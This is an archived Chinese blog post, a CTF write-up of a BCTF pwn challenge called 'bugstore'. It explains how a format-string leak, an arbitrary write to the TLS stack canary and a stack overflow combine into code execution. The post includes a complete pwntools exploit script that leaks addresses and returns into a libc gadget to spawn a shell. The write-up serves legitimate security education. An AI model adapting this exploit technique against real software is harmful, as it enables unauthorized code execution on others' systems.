---
title: BCTF 里的一个简单Pwn题 // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/BCTF-part-pwn.html
published_at: '2018-04-24'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:8e20e74dc6f76909706c4ef6d274bbc692a95e78d2990a06b38b6a11bbfe14ef
---

> **原文标题**：BCTF 里的一个简单Pwn题 // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/BCTF-part-pwn.html>
> **发布日期**：2018-04-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20180425

[bin 下载链接](https://mega.nz/#!XupFhJYb!TOn6FloGkRJs9acQDoes2SO9-8TZ3-9A69qbpnuG0wM)
这个题通过覆写fs，改写canary的值

[![](./images/01.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/fs.jpg)

## 分析

题目保护全开，有三个功能，但仅能使用一次
 (F)ormat String Bug
(A)rbitrary Write
(S)tack Overflow
(E)xit

### 功能 F

一个格式字符串漏洞，但是用的是printf_chk 所以只能做泄漏

### 功能 A

一个非可控的任意地址写

### 功能 S

栈溢出，但是有00截断

## 过程，

一开始通过 功能F泄漏各种东西，然而到复写canary的时候发现有截断。贼尴尬。后面想起来功能A可以写东西。所以利用功能A去写 fs的canary内容。

[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/bctf-pwn-01.png)

## exp

```py
#!/usr/bin/env python
# coding=utf-8
from pwn import *
#context.terminal = ['tmux','splitw','-h']
context.log_level = 'debug'
context.terminal = ['gnome-terminal', '-x', 'sh' ,'-c']

context.arch = 'amd64'

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
binsh_offset = libc.search("/bin/sh").next()
system_offset = libc.symbols['system']

# (F)ormat String Bug
# (A)rbitrary Write
# (S)tack Overflow
# (E)xit

def fortmat(payload):
	io.readuntil("Your choice:")
	io.sendline("F")
	io.sendline(payload)

def stack(payload):
	io.readuntil("Your choice:")
	io.send("S")
	io.sendline(payload)

def arbitrary(payload):
	io.readuntil("Your choice:")
	io.sendline("A")
	io.sendline(payload)

def debug():
	#break
	gdb.attach(io,'''
				break *(0x555555554000 + 0xD95)
		  		break *(0x555555554000 + 0xDD3)
		  		break *(0x555555554000 + 0xDBB)
		  		break *(0x555555554000 + 0xDC7)
		  		break *(0x555555554000 + 0xCE1)
		  		break *(0x555555554000 + 0xCE6)
		  		break *(0x555555554000 + 0xC9D)
		  		break *(0x555555554000 + 0xC10)
		  		break *(0x555555554000 + 0xC13)
		  		breka *(0x555555554000 + 0xC31)
		  		break *(0x555555554000 + 0xC55)
				  ''')

io = process("./bugstore")
raw_input('----wait debug ----')
#debug()
fortmat('%p|'*60)                       #canary 0x7fffffffde68
#leak
leakmsg = str(io.readline()).strip('|').split('|')
r8_addr = int(leakmsg[2],16)+0x28
canary = int(leakmsg[7],16)
code_base = int(leakmsg[4],16)-0xdf0
libc_base = int(leakmsg[9],16)-243-libc.symbols['__libc_start_main']

log.info("r8 addr :{}".format(hex(r8_addr)))
log.info("canary vaule:{}".format(hex(canary)))
log.info("code base:{}".format(hex(code_base)))
log.info("libc base:{}".format(hex(libc_base)))
# some addr
pop_rdi_ret = code_base+0x0000000000000e53
system_addr = libc_base+system_offset
binsh_addr = libc_base+binsh_offset

raw_input('----wait debug ----')
arbitrary(str(r8_addr))
raw_input('----wait debug ----')
canary = 'BUGSTORE'
payload = "A"*40+canary+"B"*8+p64(libc_base+0x45556)
stack(payload)
raw_input("----wait debug -----")

io.interactive()
```

EOFCHECKSUM_OK
